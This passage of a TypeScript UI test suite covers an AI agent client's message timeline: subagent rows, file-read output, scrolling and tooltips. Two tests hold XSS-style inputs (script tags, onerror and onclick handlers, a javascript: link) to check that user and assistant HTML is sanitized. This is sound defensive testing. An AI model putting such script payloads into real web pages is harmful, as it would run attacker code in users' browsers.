        id: string,
        status: OrchestrationV2Subagent["status"],
        result: string,
      ): OrchestrationV2Subagent => ({
        id: NodeId.make(id),
        threadId: ThreadId.make("thread-1"),
        runId: null,
        parentNodeId: NodeId.make("parent-root"),
        origin: "app_owned",
        createdBy: "agent",
        driver: ProviderDriverKind.make("claudeAgent"),
        providerInstanceId: ProviderInstanceId.make("claudeAgent"),
        providerThreadId: null,
        childThreadId,
        nativeTaskRef: null,
        prompt: "Simplify delivery",
        title: "Simplify delivery",
        model: null,
        status,
        result,
        startedAt: now,
        completedAt: now,
        updatedAt: now,
      });
      const tasks = [
        task("original", "interrupted", "Old interrupted progress"),
        task("continued", "completed", "Final implementation report"),
        task(
          "follow-up",
          "completed",
          "## Follow-up\n**Result:** `#` starts a comment in <Config>",
        ),
      ];
      using _threadOutlineAtom = vi
        .spyOn(environmentThreadDetails, "threadOutlineAtom")
        .mockReturnValue(
          Atom.make({
            projection: { subagents: tasks, turnItems: [], visibleTurnItems: [] },
          }) as never,
        );
      const onOpenThread = vi.fn();
      await using screen = await renderTimeline(
        (source === "delegated" ? ["continued", "follow-up"] : [source]).map((id) =>
          work(`notification-${id}`, {
            label: "Notification fallback",
            tone: "info",
            itemType: "notification",
            projectedItem: v2Item("notification", {
              id: `notification-${id}`,
              source:
                source === "legacy"
                  ? { kind: "subagent", childThreadId }
                  : { kind: "delegated_task", childThreadId, taskIds: [NodeId.make(id)] },
              outcome: "completed",
              summary: "Notification fallback",
            }),
          }),
        ),
        { onOpenThread },
      );
      if (source === "delegated") {
        expect(screen.text()).toContain("Final implementation report");
        // A result is Markdown: the row shows its text, and text that is not syntax stays.
        expect(screen.text()).toContain("Follow-up Result: # starts a comment in <Config>");
        expect(screen.text()).not.toContain("Old interrupted progress");
        await click(screen.buttons("Open Simplify delivery")[0]!);
        // A subagent's card says how it was clicked, so it opens beside the thread or in its place.
        expect(onOpenThread).toHaveBeenCalledWith(childThreadId, undefined, "primary");
      } else if (source === "legacy") {
        expect(screen.text()).toContain("Old interrupted progress");
      } else {
        expect(screen.text()).toContain("Notification fallback");
        expect(screen.text()).not.toContain("Old interrupted progress");
      }
    },
  );

  it("keeps the work disclosure per thread when a fork shares its agents", async () => {
    setup();
    using _threadOutlineAtom = vi
      .spyOn(environmentThreadDetails, "threadOutlineAtom")
      .mockReturnValue(Atom.make({ projection: { subagents: [] } }) as never);
    const subagent = (id: string) =>
      ({
        id,
        kind: "event",
        createdAt: CREATED_AT,
        projectedItem: v2Item("subagent", {
          id,
          status: "running",
          subagentId: id,
          origin: "app_owned",
          driver: "codex",
          providerInstanceId: "codex",
          childThreadId: `${id}-thread`,
          prompt: `Inspect ${id}`,
          result: null,
        }),
      }) as Entry;
    const props = baseProps();
    const parent = props.routeThreadKey;
    const fork = `${parent}-fork`;
    const timeline = (routeThreadKey: string) => (
      <MessagesTimeline
        {...props}
        routeThreadKey={routeThreadKey}
        isWorking
        runningRunId={RunId.make("run-1")}
        timelineEntries={[
          subagent("child-a"),
          subagent("child-b"),
          subagent("child-c"),
          subagent("child-d"),
        ]}
      />
    );
    await using screen = await renderElement(timeline(parent));
    const work = screen.getByRole("button", { name: /Working/ });
    await vi.waitFor(() => expect(screen.buttons("Open Subagent")).toHaveLength(3));
    await screen.getByRole("button", { name: "Show 1 more" }).click();
    await vi.waitFor(() => expect(screen.buttons("Open Subagent")).toHaveLength(4));
    await screen.getByRole("button", { name: "Show less" }).click();
    await vi.waitFor(() => expect(screen.buttons("Open Subagent")).toHaveLength(3));
    await work.click();
    await expect.element(work).toHaveAttribute("aria-expanded", "false");
    await vi.waitFor(() => {
      expect(screen.text()).toContain("4 active agents");
      expect(screen.buttons("Open Subagent")).toHaveLength(0);
    });

    await screen.rerender(timeline(fork));
    await expect.element(work).toHaveAttribute("aria-expanded", "true");

    await screen.rerender(timeline(parent));
    await expect.element(work).toHaveAttribute("aria-expanded", "false");
  });

  it("wraps fetched file reads and highlights more lines as they scroll into view", async () => {
    setup();
    const path = "/repo/src/a/long/path/to/worker.ts";
    const firstLine = `    const workerName = "${"background worker ".repeat(6)}";`;
    const lines = [
      firstLine,
      "/* A multiline comment",
      ...Array.from({ length: 36 }, () => "    continue;"),
      "*/",
      "    continue;",
    ];
    const fields = {
      id: "read-source",
      runId: null,
      toolName: "read",
      input: { path },
      updatedAt: DateTime.makeUnsafe(CREATED_AT),
    };
    const fetched = v2Item("dynamic_tool", {
      ...fields,
      output: [
        {
          type: "text",
          text: [
            `Read file ${path}, lines 2115-2154`,
            ...lines.map((text, index) => `${2115 + index}: ${text}`),
          ].join("\n"),
        },
      ],
    }) as { item: unknown };
    environmentQuery.error = null;
    environmentQuery.data = { item: fetched.item };
    await using screen = await renderTimeline(
      deriveTimelineEntriesFromVisibleTurnItems({
        visibleTurnItems: [v2Item("dynamic_tool", { ...fields, outputOmitted: true })],
        optimisticMessages: [],
      }),
      { workspaceRoot: "/repo" },
    );
    screen.container.style.width = "390px";
    const toggle = screen.button(/^Read .*worker\.ts/);
    await click(toggle);
    const output = await vi.waitFor(() => {
      const region = screen.container.querySelector<HTMLElement>('[aria-label="File contents"]');
      expect(region).not.toBeNull();
      return region!;
    });
    const codeLines = Array.from(output.querySelectorAll("code"));
    const [first, second] = codeLines;
    const last = codeLines.at(-1)!;
    expect(first?.textContent).toBe(firstLine);
    expect(first!.getBoundingClientRect().height).toBeGreaterThan(
      second!.getBoundingClientRect().height,
    );
    expect(output.scrollWidth).toBe(output.clientWidth);
    expect(output.scrollHeight).toBeGreaterThan(output.clientHeight);
    expect(screen.text()).toContain("L2115-2154");
    expect(screen.text()).not.toContain("Read file ");

    await userEvent.hover(page.getByText("worker.ts", { exact: true }));
    await vi.waitFor(() => {
      const viewport = document.querySelector('[data-slot="tooltip-viewport"]');
      expect(viewport?.textContent).toBe(path);
      expect(viewport?.querySelectorAll(":scope > span > span")).toHaveLength(
        path.split("/").length,
      );
    });

    await vi.waitFor(() => expect(first?.querySelector("span")?.style.color).toBeTruthy());
    expect(last.querySelector("span")).toBeNull();
    await act(async () => {
      output.scrollTop = output.scrollHeight;
    });
    await vi.waitFor(() => expect(last.querySelector("span")?.style.color).toBeTruthy());
    expect(codeLines[37]?.querySelector("span")?.style.color).toBe(
      second?.querySelector("span")?.style.color,
    );
    expect(last.textContent).toBe(lines.at(-1));

    await click(output);
    expect(toggle.getAttribute("aria-expanded")).toBe("true");
    await click(toggle);
    expect(screen.container.contains(output)).toBe(false);
  });

  it("shows the absolute path once in an expanded missing-file error", async () => {
    setup();
    const relativePath = "opencode/missing.txt";
    const path = `/worktrees/feature/${relativePath}`;
    const fields = {
      id: "read-missing",
      runId: null,
      status: "failed",
      toolName: "read",
      input: { path: relativePath },
      updatedAt: DateTime.makeUnsafe(CREATED_AT),
    };
    const fetched = v2Item("dynamic_tool", {
      ...fields,
      output: [{ type: "text", text: `File not found: ${relativePath}` }],
    }) as { item: unknown };
    environmentQuery.error = null;
    environmentQuery.data = { item: fetched.item };
    await using screen = await renderTimeline(
      deriveTimelineEntriesFromVisibleTurnItems({
        visibleTurnItems: [v2Item("dynamic_tool", { ...fields, outputOmitted: true })],
        optimisticMessages: [],
      }),
      { workspaceRoot: "/repo", markdownCwd: "/worktrees/feature" },
    );
    const toggle = screen.button(/^Read .*missing\.txt/);
    await click(toggle);
    const details = document.getElementById(toggle.getAttribute("aria-controls") ?? "");
    await vi.waitFor(() => {
      expect(details?.textContent).toBe(`File not found: ${path}`);
    });
  });

  it.each([
    {
      provider: "Cursor SDK",
      path: "/repo/config.json",
      content: '{\n\n  "enabled": true\n}',
      output: { content: '{\n\n  "enabled": true\n}', totalLines: 4, fileSize: 22 },
    },
    {
      provider: "Grok ACP",
      path: "/repo/README.md",
      content: "# todo_list",
      // From the archived Grok 1.0.41 todo_list recording, with the workspace path resolved.
      output: {
        type: "ReadFile",
        FileContent: {
          content: "1→# todo_list\n",
          content_concise: "1→# todo_list\n",
          absolute_path: "/repo/README.md",
          offset: null,
          raw_output: "# todo_list\n",
          total_lines: 2,
        },
      },
    },
  ])(
    "opens a whole-file $provider read without a gutter or range",
    async ({ path, content, output }) => {
      setup();
      await using screen = await renderTimeline(
        deriveTimelineEntriesFromVisibleTurnItems({
          visibleTurnItems: [
            v2Item("dynamic_tool", {
              id: "read-config",
              runId: null,
              toolName: "Read",
              input: { path },
              output,
              updatedAt: DateTime.makeUnsafe(CREATED_AT),
            }),
          ],
          optimisticMessages: [],
        }),
        { workspaceRoot: "/repo" },
      );
      const toggle = screen.button(/^Read /);
      await click(toggle);
      const details = document.getElementById(toggle.getAttribute("aria-controls") ?? "");
      const region = details?.querySelector('[aria-label="File contents"]');
      const lines = Array.from(region?.querySelectorAll("code") ?? []);
      expect(lines.map((line) => line.textContent)).toEqual(content.split("\n"));
      for (const line of lines) {
        expect(line.getBoundingClientRect().height).toBeGreaterThan(0);
      }
      expect(region?.querySelector('[aria-hidden="true"]')).toBeNull();
      expect(details?.textContent).not.toMatch(/L\d+-\d+/);
      // Copy takes the selection's text, which must keep the file's blank lines.
      const selection = document.getSelection()!;
      selection.selectAllChildren(region!);
      expect(selection.toString()).toBe(content);
      selection.removeAllRanges();
    },
  );

  it("does not keep showing the full provider retry delay while the wait runs down", async () => {
    setup();
    using _timers = fakeTimers();
    vi.setSystemTime(CREATED_AT);
    const at = DateTime.makeUnsafe(CREATED_AT);
    await using screen = await renderTimeline(
      deriveTimelineEntriesFromVisibleTurnItems({
        visibleTurnItems: [
          v2Item("error", {
            runId: null,
            status: "running",
            startedAt: at,
            updatedAt: at,
            failure: {
              class: "transport_error",
              message: "Provider unreachable.",
              code: null,
              retryable: true,
            },
            retry: { attempt: 6, maxAttempts: 10, retryDelayMs: 30_000 },
          }),
        ],
        optimisticMessages: [],
      }),
    );
    await click(screen.button(/Retrying provider/));
    await act(() => vi.advanceTimersByTimeAsync(100));
    await click(screen.buttons(/Retrying provider/).at(-1)!);
    expect(screen.text()).toContain("Provider unreachable.");

    await act(() => vi.advanceTimersByTimeAsync(20_000));

    expect(screen.text()).toContain("Provider unreachable.");
    expect(screen.text()).not.toContain("Retrying in 30s");
  });

  it("toggles an answered feedback report from the keyboard", async () => {
    setup();
    using consoleError = vi.spyOn(console, "error");
    await using screen = await renderTimeline(
      deriveTimelineEntriesFromVisibleTurnItems({
        visibleTurnItems: [
          v2Item("feedback_request", {
            feedbackStatus: "sent",
            updatedAt: DateTime.makeUnsafe(CREATED_AT),
            preview: {
              kind: "bug",
              subject: "Sample subject",
              expected: "",
              actual: "",
              workaround: "",
              trace: null,
            },
          }),
        ],
        optimisticMessages: [],
      }),
    );
    const toggle = screen.getByRole("button", { name: /Feedback for the T3 team/ });
    toggle.element().focus();
    await userEvent.keyboard("{Enter}");
    await expect.element(toggle).toHaveAttribute("aria-expanded", "true");
    await userEvent.keyboard(" ");
    await expect.element(toggle).toHaveAttribute("aria-expanded", "false");
    expect(consoleError).not.toHaveBeenCalled();
  });

  it("shows empty answers to a question in the row and its details", async () => {
    setup();
    await using screen = await renderTimeline(
      deriveTimelineEntriesFromVisibleTurnItems({
        visibleTurnItems: [
          v2Item("user_input_request", {
            updatedAt: DateTime.makeUnsafe(CREATED_AT),
            requestId: "question",
            questions: [
              {
                id: "target",
                header: "Target",
                question: "Which target?",
                options: [{ label: "Submit empty value", description: "", value: "" }],
              },
              {
                id: "extras",
                header: "Extras",
                question: "Which extras?",
                options: [],
                multiSelect: true,
              },
            ],
            questionAnswer: {
              requestId: "question",
              answers: { target: "", extras: [] },
              attachmentsByQuestionId: {},
              questionTextById: { target: "Which target?", extras: "Which extras?" },
            },
          }),
        ],
        optimisticMessages: [],
      }),
    );
    const row = screen.button(/Which target\?/);
    expect(row.textContent).toContain("Submit empty value · None selected");
    await click(row);
    await vi.waitFor(() => expect(screen.text()).toContain("Which extras?None selected"));
  });
});

describe("MessagesTimeline messages", () => {
  it("settles when equally long messages have very different rendered heights", async () => {
    const props = baseProps();
    const tall = message("a\n\n".repeat(6000), { role: "assistant" }, "tall");
    const earlier = Array.from({ length: 80 }, (_, index) =>
      message(
        `<details><summary>Reply ${index}</summary>${"compact ".repeat(2250)}</details>`,
        { role: "assistant" },
        `earlier-${index}`,
      ),
    );
    const list = message("- item\n".repeat(200), { role: "assistant" }, "list");
    const replies = Array.from({ length: 580 }, (_, index) =>
      message(`Done ${index}.`, { role: "assistant" }, `reply-${index}`),
    );
    let nestedCommits = 0;
    let maxNestedCommits = 0;
    const onRender = (_id: string, phase: string) => {
      nestedCommits = phase === "nested-update" ? nestedCommits + 1 : 0;
      maxNestedCommits = Math.max(maxNestedCommits, nestedCommits);
    };
    const timeline = (entries: Entry[]) => (
      <Profiler id="timeline" onRender={onRender}>
        <MessagesTimeline {...props} timelineEntries={entries} />
      </Profiler>
    );
    await using screen = await renderElement(timeline([list, tall]));
    (screen.container as HTMLElement).style.height = "2560px";
    await vi.waitFor(() =>
      expect(props.listRef.current?.getState().sizeAtIndex(1)).toBeGreaterThan(100_000),
    );
    const viewport = props.listRef.current!.getScrollableNode()!;
    await act(() => {
      viewport.scrollTop = 0;
      viewport.dispatchEvent(new Event("scroll"));
    });
    await vi.waitFor(() =>
      expect(props.listRef.current!.getState().sizeAtIndex(0)).toBeGreaterThan(4_000),
    );
    const entries = [...earlier, list, tall, ...replies];
    await screen.rerender(timeline(entries));
    await act(() => {
      void props.listRef.current!.scrollToIndex({ index: 0, animated: false });
    });
    await vi.waitFor(async () => {
      await act(() => {
        viewport.scrollTop = 0;
        viewport.dispatchEvent(new Event("scroll"));
      });
      expect(screen.text().includes("Reply 0")).toBe(true);
      expect(props.listRef.current!.getState().sizeAtIndex(0)).toBeGreaterThan(0);
    });
    await act(() => {
      viewport.scrollTop = viewport.scrollHeight;
      viewport.dispatchEvent(new Event("scroll"));
    });
    await vi.waitFor(() => {
      expect(props.listRef.current!.getState().sizeAtIndex(entries.length - 1)).toBeLessThan(100);
      expect(screen.text()).toContain("Done 579.");
    });
    expect(maxNestedCommits).toBeLessThan(20);
  });

  it("keeps rows in item order after a reload or thread switch, before any timer runs", async () => {
    setup();
    // NVDA's browse mode keeps the first DOM order it reads, so a timer that sorts rows later is too late.
    using _timers = fakeTimers();
    const thread = (name: string) =>
      Array.from({ length: 120 }, (_, index) =>
        message(
          `${name} turn ${index}:\n\n${"x ".repeat(200)}`,
          { role: index % 2 === 0 ? "user" : "assistant" },
          `${name}-${index}`,
        ),
      );
    const props = baseProps();
    await using screen = await renderElement(
      <MessagesTimeline {...props} timelineEntries={thread("A")} />,
    );
    const turnsInDomOrder = () =>
      [...screen.container.querySelectorAll("h3")].map((heading) =>
        Number(/turn (\d+):/.exec(heading.parentElement?.textContent ?? "")?.[1]),
      );
    const expectItemOrder = () => {
      const turns = turnsInDomOrder();
      expect(turns).toEqual(turns.toSorted((a, b) => a - b));
    };

    expect(screen.text()).toContain("A turn 118:");
    expect(turnsInDomOrder()).toContain(0);
    expectItemOrder();

    await screen.rerender(
      <MessagesTimeline
        {...props}
        routeThreadKey={`${props.routeThreadKey}-other`}
        timelineEntries={thread("B")}
      />,
    );
    expect(screen.text()).toContain("B turn 118:");
    expect(screen.text()).not.toContain("A turn");
    expectItemOrder();
  });

  it("opens a working parent thread at its end without landing short", async () => {
    setup();
    const props = baseProps();
    const parent = Array.from({ length: 30 }, (_, index) =>
      message(
        `Parent turn ${index}:\n\n${"x ".repeat(200)}`,
        { role: index % 2 === 0 ? "user" : "assistant" },
        `parent-${index}`,
      ),
    );
    await using screen = await renderElement(
      <MessagesTimeline
        {...props}
        parentThreadLink={{ title: "Parent thread", open: () => {} }}
        timelineEntries={[message("Short child reply.", { role: "assistant" }, "child-0")]}
      />,
    );
    expect(screen.text()).toContain("Subagent of");
    const viewport = props.listRef.current!.getScrollableNode()!;
    const end = () => viewport.scrollHeight - viewport.clientHeight;
    // Distance from the end as each scroll lands, against the content height at that moment.
    const shortfalls: number[] = [];
    viewport.addEventListener("scroll", () =>
      shortfalls.push(Math.round(end() - viewport.scrollTop)),
    );

    // A working parent's footer (queued turns, its subagents) is taller than the child's.
    await screen.rerender(
      <MessagesTimeline
        {...props}
        routeThreadKey={`${props.routeThreadKey}-parent`}
        timelineEntries={parent}
        footer={<div style={{ height: 300 }}>Waiting on 4 subagents</div>}
        isWorking
      />,
    );
    await vi.waitFor(() => {
      expect(screen.text()).toContain("Parent turn 29:");
      expect(end() - viewport.scrollTop).toBeLessThanOrEqual(1);
      expect(shortfalls.length).toBeGreaterThan(0);
    });

    expect(shortfalls).toEqual(shortfalls.map(() => 0));
  });

  it("opens at the last user message and lets go of the end when the reply overflows", async () => {
    using _settings = openThreadsAtLastUserMessage();
    const props = baseProps();
    const onIsAtEndChange = vi.fn();
    await using screen = await renderElement(
      <MessagesTimeline
        {...props}
        onIsAtEndChange={onIsAtEndChange}
        timelineEntries={[
          message("Earlier question.", {}, "question-0"),
          message("Earlier answer.\n\n".repeat(40), { role: "assistant" }, "answer-0"),
          message("Latest question.", {}, "question-1"),
          message("Latest answer.\n\n".repeat(80), { role: "assistant" }, "answer-1"),
        ]}
      />,
    );
    const viewport = props.listRef.current!.getScrollableNode()!;
    await vi.waitFor(() => {
      const question = page.getByText("Latest question.").element();
      const offset = question.getBoundingClientRect().top - viewport.getBoundingClientRect().top;
      expect(offset).toBeGreaterThanOrEqual(0);
      expect(offset).toBeLessThan(80);
      expect(viewport.scrollHeight - viewport.clientHeight - viewport.scrollTop).toBeGreaterThan(1);
      expect(onIsAtEndChange).toHaveBeenLastCalledWith(false);
    });
    expect(screen.text()).toContain("Latest answer.");
  });

  it.each([
    { role: "assistant" as const, action: "Reply to this response" },
    { role: "user" as const, action: "Copy message" },
  ])("keeps $role message actions visible while the pointer is on their tooltip", async (row) => {
    setup();
    const at = DateTime.makeUnsafe(CREATED_AT);
    const timelineEntries =
      row.role === "user"
        ? [message("A finished message.")]
        : deriveTimelineEntriesFromVisibleTurnItems({
            visibleTurnItems: [
              v2Item("assistant_message", {
                id: "tooltip-reply",
                messageId: MessageId.make("tooltip-reply"),
                text: "A finished message.",
                streaming: false,
                startedAt: at,
                completedAt: at,
                updatedAt: at,
              }),
            ],
            optimisticMessages: [],
          });
    await using screen = await renderElement(
      <SharedTooltipProvider>
        <MessagesTimeline
          {...baseProps()}
          timelineEntries={timelineEntries}
          onReplyToResponse={() => true}
        />
      </SharedTooltipProvider>,
    );
    await userEvent.hover(page.getByText("A finished message.", { exact: true }));
    const button = await vi.waitFor(() => screen.button(row.action));
    const actions = button.closest<HTMLElement>(".transition-opacity")!;
    await expect.element(actions).toHaveStyle({ opacity: "1" });

    await userEvent.hover(button);
    await expect.element(button).toHaveAttribute("aria-describedby");
    const popup = await vi.waitFor(() => {
      const element = document.getElementById(button.getAttribute("aria-describedby")!);
      expect(element).not.toBeNull();
      // Before its opening transition starts, the popup has no animations either. Hovering it while
      // it scales makes Playwright scroll the page, which moves the button away and closes it.
      expect(element!.hasAttribute("data-starting-style")).toBe(false);
      expect(element!.getAnimations({ subtree: true })).toHaveLength(0);
      return element!;
    });
    await userEvent.hover(popup);
    await vi.waitFor(() => {
      expect(popup.matches(":hover")).toBe(true);
      expect(actions.getAnimations()).toHaveLength(0);
    });
    expect(button.getAttribute("aria-describedby")).toBe(popup.id);
    expect(getComputedStyle(actions).opacity).toBe("1");
  });

  it("renders unsafe user HTML as inert source text", async () => {
    const source =
      '<script>globalThis.__t3Xss = 1</script><img src="x" onerror="globalThis.__t3Xss = 2">';
    await using screen = await renderTimeline([message(source)]);
    expect(screen.text()).toContain(source);
    expect(screen.container.querySelector("script, img")).toBeNull();
    expect((globalThis as { __t3Xss?: number }).__t3Xss).toBeUndefined();
  });

  it("renders sanitized raw HTML in assistant messages", async () => {
    await using screen = await renderTimeline([
      message(
        [
          '<details onclick="globalThis.__t3Xss = 1">',
          "<summary>Safe details</summary>",
          "<script>globalThis.__t3Xss = 2</script>",
          '<img src="x" onerror="globalThis.__t3Xss = 3">',
          '<a href="javascript:globalThis.__t3Xss = 4">Unsafe link</a>',
          "</details>",
        ].join(""),
        { role: "assistant" },
      ),
    ]);
    expect(screen.container.querySelector("[data-markdown-details]")?.textContent).toContain(
      "Safe details",
    );
    expect(screen.text()).not.toContain("<details");
    expect(screen.container.querySelector("script, [onclick], [onerror]")).toBeNull();
    expect(screen.container.innerHTML).not.toContain("javascript:");
    await click(screen.button("Safe details"));
    expect((globalThis as { __t3Xss?: number }).__t3Xss).toBeUndefined();
  });

  const disclosureModes = ["inline", "delayed"];
  it.each(disclosureModes)("keeps the scroll position when toggling %s output", async (mode) => {
    const inline = mode === "inline" || mode === "at-end";
    setup();
    environmentQuery.data =
      mode === "grouped-end"
        ? {
            output: { text: `${"output line\n".repeat(10)}TOOL_INPUT_END`, truncated: false },
            running: false,
          }
        : null;
    environmentQuery.error = null;
    const props = baseProps();
    const composerOverlayHeight = mode === "grouped-end" ? 140 : 200;
    const tallEntries = Array.from({ length: 12 }, (_, index) =>
      message(
        `Message ${index}\n\n${"Long paragraph. ".repeat(80)}`,
        { role: "assistant" },
        `tall-${index}`,
      ),
    );
    const projectedItem = makeStreamingTimelineFixture().visibleTurnItems[1]!;
    const source = {
      detail: () => Atom.make(AsyncResult.initial()),
      commandOutput: () => Atom.make(AsyncResult.initial()),
    };
    let routeThreadKey = props.routeThreadKey;
    const timeline = () => (
      <MessagesTimeline
        {...props}
        routeThreadKey={routeThreadKey}
        liveFollowEnabled={mode === "at-end"}
        isWorking={mode === "at-end"}
        {...(inline
          ? {}
          : {
              turnItemSource: {
                detail: () => source.detail(),
                commandOutput: () => source.commandOutput(),
              },
            })}
        contentInsetEndAdjustment={composerOverlayHeight}
        timelineEntries={[
          ...tallEntries.slice(0, 6),
          {
            id: "tool-near-composer",
            kind: "work",
            createdAt: CREATED_AT,
            entry: {
              id: "tool-near-composer",
              createdAt: CREATED_AT,
              label: "Example tool",
              toolTitle: "Example tool",
              tone: "tool",
              itemType: "dynamic_tool",
              toolLifecycleStatus: "completed",
              toolData: { input: { query: `${"x".repeat(1200)} TOOL_INPUT_END` } },
              ...(inline
                ? {}
                : {
                    itemType: "command_execution",
                    projectedItem,
                    structuredPayload: projectedItem.item,
                  }),
            },
          },
          ...(mode.startsWith("grouped-")
            ? [
                {
                  id: "another-tool",
                  kind: "work" as const,
                  createdAt: CREATED_AT,
                  entry: {
                    id: "another-tool",
                    createdAt: CREATED_AT,
                    label: "Other tool",
                    tone: "tool" as const,
                    itemType: "dynamic_tool" as const,
                    toolLifecycleStatus: "completed" as const,
                    toolData: { input: { query: "other" } },
                  },
                },
              ]
            : []),
          ...(mode === "grouped-end"
            ? [message("Completed.", { role: "assistant" }, "final-message")]
            : mode === "at-end"
              ? [message("Done.", { role: "assistant" }, "final-message")]
              : tallEntries.slice(6)),
        ]}
      />
    );
    await using screen = await renderElement(
      mode === "grouped-delayed" ? (
        <MessagesTimeline {...props} timelineEntries={[message("Previous thread")]} />
      ) : (
        timeline()
      ),
    );
    if (mode === "grouped-end") screen.container.style.height = "648px";
    await vi.waitFor(() => expect(props.listRef.current?.getScrollableNode()).toBeTruthy());
    const viewport = props.listRef.current!.getScrollableNode()!;
    if (mode === "grouped-delayed") {
      routeThreadKey = `${routeThreadKey}-switched`;
      await screen.rerender(timeline());
      await vi.waitFor(() => expect(viewport.scrollHeight).toBeGreaterThan(3000));
      await act(() => viewport.dispatchEvent(new WheelEvent("wheel", { deltaY: -1 })));
    }
    if (mode.startsWith("grouped-")) {
      const group = () =>
        screen.container.querySelector<HTMLElement>(
          '[data-timeline-row-kind="work-toggle"] button',
        );
      // Rows above the group are measured after the first scroll lands, so the
      // group can settle off screen, where its expanded rows never mount.
      await vi.waitFor(async () => {
        await act(() => {
          void props.listRef.current!.scrollToIndex({ index: 6, animated: false });
        });
        const viewportRect = viewport.getBoundingClientRect();
        const groupRect = group()?.getBoundingClientRect();
        expect(groupRect?.top).toBeGreaterThanOrEqual(viewportRect.top);
        expect(groupRect?.bottom).toBeLessThanOrEqual(viewportRect.bottom - composerOverlayHeight);
      });
      await click(group()!);
      await vi.waitFor(() =>
        expect(
          screen.container.querySelector('[data-work-entry-id="tool-near-composer"]'),
        ).not.toBeNull(),
      );
      if (mode === "grouped-delayed") {
        await click(
          screen.container.querySelector<HTMLElement>('[data-work-entry-id="tool-near-composer"]')!,
        );
        await vi.waitFor(() => expect(screen.text()).toContain("Loading output"));
        await click(group()!);
      }
    }
    const header = () => {
      if (mode === "grouped-end")
        return screen.container.querySelector<HTMLElement>(
          '[data-work-entry-id="tool-near-composer"]',
        )!;
      if (mode === "grouped-delayed")
        return screen.container.querySelector<HTMLElement>(
          '[data-timeline-row-kind="work-toggle"] button',
        )!;
      const rows = screen.container.querySelectorAll<HTMLElement>(
        '[data-timeline-row-kind="work"] [role="button"]',
      );
      if (!rows[0]) throw new Error(screen.text());
      return rows[0];
    };
    const visibleBottom = () => viewport.getBoundingClientRect().bottom - composerOverlayHeight;
    await act(() => {
      void props.listRef.current!.scrollToIndex({ index: 6, animated: false });
    });
    if (mode === "at-end") {
      await act(() => {
        void props.listRef.current!.scrollToEnd({ animated: false });
      });
      await vi.waitFor(() => expect(props.listRef.current!.getState().isFollowingEnd).toBe(true));
    } else {
      await vi.waitFor(async () => {
        await act(() => {
          viewport.scrollTop += header().getBoundingClientRect().bottom - (visibleBottom() - 8);
          viewport.dispatchEvent(new Event("scroll"));
        });
        expect(resolveTimelineIsAtEnd(props.listRef.current!.getState())).toBe(false);
        expect(header().getBoundingClientRect().bottom).toBeLessThanOrEqual(visibleBottom());
        expect(header().getBoundingClientRect().top).toBeGreaterThan(
          viewport.getBoundingClientRect().top,
        );
      });
    }

    const disclosureHeight = () => {
      const content =
        mode === "grouped-delayed"
          ? viewport.querySelector("[data-tool-group-scroll]")
          : header().closest("[data-timeline-row-id]");
      const rowId = content?.closest<HTMLElement>("[data-timeline-row-id]")?.dataset.timelineRowId;
      const state = props.listRef.current!.getState();
      const index = rowId === undefined ? undefined : state.indexByKey(rowId);
      return index === undefined ? 0 : state.sizeAtIndex(index);
    };
    const scrollTop = viewport.scrollTop;
    const collapsedHeight = disclosureHeight();
    const headerTop = header().getBoundingClientRect().top;
    await click(header());
    if (!inline && mode !== "grouped-end") {
      await vi.waitFor(() => expect(screen.text()).toContain("Loading output"));
      environmentQuery.data = {
        output: { text: `${"output line\n".repeat(20)}TOOL_INPUT_END`, truncated: false },
        running: false,
      };
      await screen.rerender(timeline());
    }
    await vi.waitFor(() => {
      expect(screen.text()).toContain("TOOL_INPUT_END");
      expect(disclosureHeight()).toBeGreaterThan(collapsedHeight);
    });
    expect(Math.abs(viewport.scrollTop - scrollTop)).toBeLessThanOrEqual(1);
    expect(Math.abs(header().getBoundingClientRect().top - headerTop)).toBeLessThanOrEqual(1);

    await click(header());
    await vi.waitFor(() => {
      expect(screen.text()).not.toContain("TOOL_INPUT_END");
      expect(disclosureHeight()).toBeLessThanOrEqual(collapsedHeight + 1);
    });
    expect(Math.abs(viewport.scrollTop - scrollTop)).toBeLessThanOrEqual(1);
    expect(Math.abs(header().getBoundingClientRect().top - headerTop)).toBeLessThanOrEqual(1);
  });

  // regression: a message sent in a thread opened at its tail was pinned to the top over blank space
  it("keeps a sent message at the end while earlier history is not loaded", async () => {
    setup();
    const tail = Array.from({ length: 12 }, (_, index) =>
      message(
        `Finding ${index}\n\n${"detail line\n\n".repeat(4)}`,
        { role: "assistant" },
        `tail-${index}`,
      ),
    );
    const sent = message("Can you also check the mobile build?", {}, "sent");
    const props = {
      ...baseProps(),
      historyControls: {
        hasMoreHistory: true,
        loading: false,
        error: null,
        onLoadEarlier: () => {},
      },
    };
    const timeline = (sending: Partial<TimelineProps>, entries: Entry[]) => (
      <div style={{ height: 480, width: 720 }}>
        <MessagesTimeline {...props} {...sending} timelineEntries={entries} />
      </div>
    );
    await using screen = await renderElement(timeline({}, tail));
    const viewport = screen.container.querySelector<HTMLElement>(".messages-timeline-scroll")!;
    const distanceFromEnd = () =>
      viewport.scrollHeight - viewport.clientHeight - viewport.scrollTop;
    await vi.waitFor(() => {
      expect(viewport.scrollTop).toBeGreaterThan(200);
      expect(distanceFromEnd()).toBeLessThan(2);
    });
    await screen.rerender(
      timeline({ isWorking: true, anchorMessageId: MessageId.make("sent") }, [...tail, sent]),
    );
    await vi.waitFor(() => {
      const row = screen.container.querySelector('[data-timeline-row-id="entry-sent"]');
      expect(row).not.toBeNull();
      const spaceUnderSent =
        viewport.getBoundingClientRect().bottom - row!.getBoundingClientRect().bottom;
      expect(spaceUnderSent + distanceFromEnd()).toBeLessThan(viewport.clientHeight / 2);
      expect(distanceFromEnd()).toBeLessThan(2);
    });
  });
});

const CITATION_REQUEST = {
  key: "activation-1",
  citation: {
    version: 1,
    environmentId: ENVIRONMENT_ID,
    threadId: ThreadId.make("thread-cited"),
    messageId: MessageId.make("cited"),
    text: "the cited answer",
    start: 0,
    end: 16,
    prefix: "",
    suffix: "",
  },
} satisfies NonNullable<TimelineProps["citationRequest"]>;

describe("MessagesTimeline citations", () => {
  const routeThreadKey = "environment-local:thread-quote";
  const commentButton = () => page.getByRole("button", { name: "Comment on selection (C)" });
  const toolbar = () => page.getByRole("group", { name: "Selected text" });
  const commentInput = () => page.getByRole("textbox", { name: "Comment on selected text" });

  const sentEntry = (text: string): Entry => ({
    id: "sent",
    kind: "sent-message",
    createdAt: CREATED_AT,
    runId: RunId.make("run-sent"),
    text,
  });

  async function selectText(text: string, from = 0, to = text.length) {
    const target = page.getByText(text, { exact: true });
    await expect.element(target).toHaveStyle({ pointerEvents: "auto" });
    const element = target.element();
    const node = element.firstChild!;
    await act(() => {
